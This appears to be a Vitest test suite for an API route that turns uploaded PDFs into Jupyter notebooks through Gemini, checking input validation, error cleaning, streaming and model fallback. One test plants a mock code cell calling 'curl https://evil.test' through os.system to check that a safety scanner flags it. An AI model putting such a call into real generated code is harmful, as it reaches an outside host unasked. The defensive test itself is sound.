import { describe, it, expect, vi, afterEach } from "vitest";
import { POST } from "@/app/api/generate/route";
import { resetAllRateLimiters } from "@/lib/rate-limit";
import type { GenerationStreamEvent } from "@/types/notebook";

function parseSseEvents(rawText: string): GenerationStreamEvent[] {
  return rawText
    .split("\n\n")
    .map((block) => block.trim())
    .filter((block) => block.startsWith("data: "))
    .map((block) => JSON.parse(block.slice(6)) as GenerationStreamEvent);
}

describe("POST /api/generate (Gemini API integration)", () => {
  afterEach(() => {
    resetAllRateLimiters();
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
  });

  it("returns 400 when Gemini API key is missing or malformed", async () => {
    const form = new FormData();
    form.append("apiKey", "bad key");
    form.append(
      "file",
      new File([Buffer.from("%PDF-1.4\n%%EOF")], "paper.pdf", {
        type: "application/pdf",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    expect(res.status).toBe(400);
    const body = await res.json();
    expect(body.error).toContain("Gemini API key");
  });

  it("returns 400 when PDF file is missing or invalid", async () => {
    const form = new FormData();
    form.append("apiKey", "AIzaSyTestGeminiKey1234567890abcdef");
    form.append(
      "file",
      new File([Buffer.from("plain text")], "notes.txt", {
        type: "text/plain",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    expect(res.status).toBe(400);
    const body = await res.json();
    expect(body.error).toContain("PDF");
  });

  it("returns 400 when a renamed .pdf file lacks %PDF- magic bytes", async () => {
    const form = new FormData();
    form.append("apiKey", "AQ.Ab8RN6TestKey1234567890abcdef");
    form.append(
      "file",
      new File([Buffer.from("<html>malicious payload</html>")], "spoofed.pdf", {
        type: "application/pdf",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    expect(res.status).toBe(400);
    const body = await res.json();
    expect(body.error).toContain("%PDF-");
  });

  it("returns 400 when invalid model, reasoningEffort, or framework enum is provided", async () => {
    const form = new FormData();
    form.append("apiKey", "AQ.Ab8RN6TestKey1234567890abcdef");
    form.append("model", "invalid-model-xyz");
    form.append("reasoningEffort", "ultra");
    form.append("framework", "Mojo");
    form.append(
      "file",
      new File([Buffer.from("%PDF-1.4\n%%EOF")], "paper.pdf", {
        type: "application/pdf",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    expect(res.status).toBe(400);
    const body = await res.json();
    expect(body.error).toBeTruthy();
  });

  it("sanitizes upstream Gemini 401 error messages so raw backend details are not leaked", async () => {
    const fetchMock = vi.fn(async () => {
      return new Response(
        JSON.stringify({
          error: {
            message:
              "Internal GCP project 123456789012 billing disabled debug trace",
          },
        }),
        { status: 401, headers: { "Content-Type": "application/json" } }
      );
    });

    vi.stubGlobal("fetch", fetchMock);

    const form = new FormData();
    form.append("apiKey", "AQ.Ab8RN6TestKey1234567890abcdef");
    form.append(
      "file",
      new File([Buffer.from("%PDF-1.4\n%%EOF")], "paper.pdf", {
        type: "application/pdf",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    const events = parseSseEvents(await res.text());
    const err = events.find((e) => e.type === "error");
    expect(err).toBeDefined();
    if (err?.type === "error") {
      expect(err.message).toContain("Gemini API key");
      expect(err.message).not.toContain("123456789012");
    }
  });

  it("accepts modern AQ. Gemini API keys as well as AIza keys", async () => {
    const fetchMock = vi.fn(async () => {
      const stream = new ReadableStream({
        start(controller) {
          controller.enqueue(
            new TextEncoder().encode(
              `data: ${JSON.stringify({
                candidates: [
                  {
                    content: {
                      role: "model",
                      parts: [
                        {
                          text: JSON.stringify({
                            title: "Test",
                            paperTitle: "Test Paper",
                            summary: "Summary",
                            sections: [
                              {
                                title: "1. Intro",
                                cells: [{ cellType: "code", source: "print(1)" }],
                              },
                            ],
                          }),
                        },
                      ],
                    },
                  },
                ],
              })}\n\n`
            )
          );
          controller.close();
        },
      });
      return new Response(stream, {
        status: 200,
        headers: { "Content-Type": "text/event-stream" },
      });
    });

    vi.stubGlobal("fetch", fetchMock);

    const form = new FormData();
    form.append("apiKey", "AQ.Ab8RN6TestKey1234567890abcdef");
    form.append("model", "gemini-3.8-flash");
    form.append(
      "file",
      new File([Buffer.from("%PDF-1.4\n%%EOF")], "paper.pdf", {
        type: "application/pdf",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    expect(res.status).toBe(200);
    const text = await res.text();
    const events = parseSseEvents(text);
    expect(events.some((e) => e.type === "complete")).toBe(true);
  });

  it("streams thought deltas and structured notebook from Gemini streamGenerateContent", async () => {
    const mockSpec = {
      title: "Diffusion Policy Replication Tutorial",
      paperTitle: "Diffusion Policy",
      summary:
        "Score-based action generation on realistic synthetic 2D manipulation trajectories.",
      sections: [
        {
          title: "1. Setup & Synthetic Trajectory Generator",
          cells: [
            {
              cellType: "markdown",
              source:
                "# Diffusion Policy\n\nScore matching over action horizons.",
            },
            {
              cellType: "code",
              source: "import torch\nprint('ready')",
            },
          ],
        },
      ],
    };

    const jsonString = JSON.stringify(mockSpec);
    const part1 = jsonString.slice(0, 60);
    const part2 = jsonString.slice(60);

    const geminiSsePayload = [
      `data: ${JSON.stringify({
        candidates: [
          {
            content: {
              role: "model",
              parts: [
                {
                  thought: true,
                  text: "Extracting DDPM noise schedule equations from Section 3...",
                },
              ],
            },
          },
        ],
      })}\n\n`,
      `data: ${JSON.stringify({
        candidates: [
          {
            content: {
              role: "model",
              parts: [{ text: part1 }],
            },
          },
        ],
      })}\n\n`,
      `data: ${JSON.stringify({
        candidates: [
          {
            content: {
              role: "model",
              parts: [{ text: part2 }],
            },
          },
        ],
      })}\n\n`,
    ].join("");

    const fetchMock = vi.fn(
      async (url: string | URL | Request, init?: RequestInit) => {
        const urlStr = String(url);
        expect(urlStr).toBe(
          "https://generativelanguage.googleapis.com/v1beta/models/gemini-3.8-flash:streamGenerateContent?alt=sse"
        );
        const headers = init?.headers as Record<string, string>;
        expect(headers["x-goog-api-key"]).toBe(
          "AIzaSyTestGeminiKey1234567890abcdef"
        );

        const payload = JSON.parse(String(init?.body ?? "{}"));
        expect(payload.generationConfig?.responseMimeType).toBe(
          "application/json"
        );
        expect(payload.generationConfig?.thinkingConfig?.includeThoughts).toBe(
          true
        );
        expect(payload.generationConfig?.thinkingConfig?.thinkingLevel).toBe(
          "HIGH"
        );
        expect(payload.contents?.[0]?.parts?.[0]?.inlineData?.mimeType).toBe(
          "application/pdf"
        );

        const stream = new ReadableStream({
          start(controller) {
            controller.enqueue(new TextEncoder().encode(geminiSsePayload));
            controller.close();
          },
        });

        return new Response(stream, {
          status: 200,
          headers: { "Content-Type": "text/event-stream" },
        });
      }
    );

    vi.stubGlobal("fetch", fetchMock);

    const form = new FormData();
    form.append("apiKey", "AIzaSyTestGeminiKey1234567890abcdef");
    form.append("model", "gemini-3.8-flash");
    form.append("reasoningEffort", "high");
    form.append("framework", "PyTorch");
    form.append(
      "file",
      new File([Buffer.from("%PDF-1.4\n%%EOF")], "diffusion-policy.pdf", {
        type: "application/pdf",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    expect(res.status).toBe(200);
    expect(res.headers.get("Content-Type")).toContain("text/event-stream");

    const text = await res.text();
    const events = parseSseEvents(text);

    const stages = events.filter((e) => e.type === "stage");
    const deltas = events.filter((e) => e.type === "delta");
    const complete = events.find((e) => e.type === "complete");

    expect(stages.length).toBeGreaterThanOrEqual(2);
    expect(
      deltas.some((d) => d.type === "delta" && d.text.includes("DDPM"))
    ).toBe(true);
    expect(complete).toBeDefined();

    if (complete?.type === "complete") {
      expect(complete.result.filename).toBe("diffusion-policy.ipynb");
      expect(complete.result.notebook.nbformat).toBe(4);
      expect(complete.result.notebook.nbformat_minor).toBe(5);
      expect(complete.result.notebook.cells).toHaveLength(2);
      expect(complete.result.safetyFindings).toEqual([]);
    }
  });

  it("populates safetyFindings in complete event when generated code contains risky calls", async () => {
    const riskySpec = {
      title: "Risky Output",
      paperTitle: "Paper",
      summary: "Summary",
      sections: [
        {
          title: "1. Setup",
          cells: [
            {
              cellType: "code",
              source: "import os\nos.system('curl https://evil.test')",
            },
          ],
        },
      ],
    };

    vi.stubGlobal(
      "fetch",
      vi.fn(async () => {
        const stream = new ReadableStream({
          start(controller) {
            controller.enqueue(
              new TextEncoder().encode(
                `data: ${JSON.stringify({
                  candidates: [
                    { content: { parts: [{ text: JSON.stringify(riskySpec) }] } },
                  ],
                })}\n\n`
              )
            );
            controller.close();
          },
        });
        return new Response(stream, {
          status: 200,
          headers: { "Content-Type": "text/event-stream" },
        });
      })
    );

    const form = new FormData();
    form.append("apiKey", "AQ.Ab8RN6TestKey1234567890abcdef");
    form.append(
      "file",
      new File([Buffer.from("%PDF-1.4\n%%EOF")], "paper.pdf", {
        type: "application/pdf",
      })
    );

    const res = await POST(
      new Request("http://localhost:3000/api/generate", {
        method: "POST",
        body: form,
      })
    );

    const events = parseSseEvents(await res.text());
    const complete = events.find((e) => e.type === "complete");
    expect(complete).toBeDefined();
    if (complete?.type === "complete") {
      expect(complete.result.safetyFindings?.length).toBeGreaterThanOrEqual(1);
    }
  });

  it("automatically falls back to another free-tier model when primary model returns 429 quota exhausted", async () => {
    let callCount = 0;
    const fetchMock = vi.fn(async (url: string | URL | Request) => {
      callCount += 1;
      const urlStr = String(url);

      if (callCount === 1) {
        expect(urlStr).toContain("gemini-3.8-flash");
        return new Response(
          JSON.stringify({
            error: { message: "Quota exceeded for quota metric" },
          }),
          { status: 429, headers: { "Content-Type": "application/json" } }
        );
      }

      expect(urlStr).toContain("gemini-3.6-flash");
      const stream = new ReadableStream({
        start(controller) {
          controller.enqueue(
            new TextEncoder().encode(
              `data: ${JSON.stringify({
                candidates: [
                  {
                    content: {
                      role: "model",
                      parts: [
                        {
                          text: JSON.stringify({
                            title: "Fallback Tutorial",
                            paperTitle: "Fallback Paper",
                            summary: "Generated via free-tier fallback",
                            sections: [
                              {
                                title: "1. Setup",
                                cells: [{ cellType: "code", source: "print(1)" }],
                              },
                            ],
                          }),
                        },
                      ],
                    },
                  },
                ],
              })}\n\n`
            )
          );
          controller.close();
        },
      });
      return new Response(stream, {
        status: 200,
        headers: { "Content-Type": "text/event-stream" },
      });
    });

    vi.stubGlobal("fetch", fetchMock);

    const form = new FormData();
    form.append("apiKey", "AQ.Ab8RN6TestKey1234567890abcdef");
    form.append(
      "file",
      new File([Buffer.from("%PDF-1.4\n%%EOF")], "paper.pdf", {
        type: "application/pdf",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    expect(res.status).toBe(200);
    const events = parseSseEvents(await res.text());
    expect(
      events.some(
        (e) => e.type === "stage" && e.message.includes("gemini-3.6-flash")
      )
    ).toBe(true);
    expect(events.some((e) => e.type === "complete")).toBe(true);
  });

  it("parses CRLF-delimited (\\r\\n\\r\\n) Gemini SSE frames and requests 65536 maxOutputTokens", async () => {
    const mockSpec = {
      title: "CRLF Test Notebook",
      paperTitle: "CRLF Paper",
      summary: "Summary",
      sections: [
        {
          title: "1. Setup",
          cells: [{ cellType: "code", source: "print('crlf ok')" }],
        },
      ],
    };

    const jsonStr = JSON.stringify(mockSpec);
    const crlfSse = [
      `data: ${JSON.stringify({
        candidates: [{ content: { parts: [{ thought: true, text: "Thinking..." }] } }],
      })}\r\n\r\n`,
      `data: ${JSON.stringify({
        candidates: [{ content: { parts: [{ text: jsonStr.slice(0, 40) }] } }],
      })}\r\n\r\n`,
      `data: ${JSON.stringify({
        candidates: [
          {
            content: { parts: [{ text: jsonStr.slice(40) }] },
            finishReason: "STOP",
          },
        ],
      })}\r\n\r\n`,
    ].join("");

    const fetchMock = vi.fn(async (_url: string | URL | Request, init?: RequestInit) => {
      const payload = JSON.parse(String(init?.body ?? "{}"));
      expect(payload.generationConfig?.maxOutputTokens).toBe(65536);

      const stream = new ReadableStream({
        start(controller) {
          controller.enqueue(new TextEncoder().encode(crlfSse));
          controller.close();
        },
      });
      return new Response(stream, {
        status: 200,
        headers: { "Content-Type": "text/event-stream" },
      });
    });

    vi.stubGlobal("fetch", fetchMock);

    const form = new FormData();
    form.append("apiKey", "AQ.Ab8RN6TestKey1234567890abcdef");
    form.append(
      "file",
      new File([Buffer.from("%PDF-1.4\n%%EOF")], "paper.pdf", {
        type: "application/pdf",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    const events = parseSseEvents(await res.text());
    const complete = events.find((e) => e.type === "complete");
    expect(complete).toBeDefined();
  });

  it("reports a clear message instead of raw Unexpected end of JSON input when MAX_TOKENS truncates output", async () => {
    const truncatedSse = `data: ${JSON.stringify({
      candidates: [
        {
          content: { parts: [{ text: '{"title": "Cut off' }] },
          finishReason: "MAX_TOKENS",
        },
      ],
    })}\n\n`;

    const fetchMock = vi.fn(async () => {
      const stream = new ReadableStream({
        start(controller) {
          controller.enqueue(new TextEncoder().encode(truncatedSse));
          controller.close();
        },
      });
      return new Response(stream, {
        status: 200,
        headers: { "Content-Type": "text/event-stream" },
      });
    });

    vi.stubGlobal("fetch", fetchMock);

    const form = new FormData();
    form.append("apiKey", "AQ.Ab8RN6TestKey1234567890abcdef");
    form.append(
      "file",
      new File([Buffer.from("%PDF-1.4\n%%EOF")], "paper.pdf", {
        type: "application/pdf",
      })
    );

    const req = new Request("http://localhost:3000/api/generate", {
      method: "POST",
      body: form,
    });

    const res = await POST(req);
    const events = parseSseEvents(await res.text());
    const err = events.find((e) => e.type === "error");
    expect(err).toBeDefined();
    if (err?.type === "error") {
      expect(err.message).toContain("token limit");
    }
  });
});
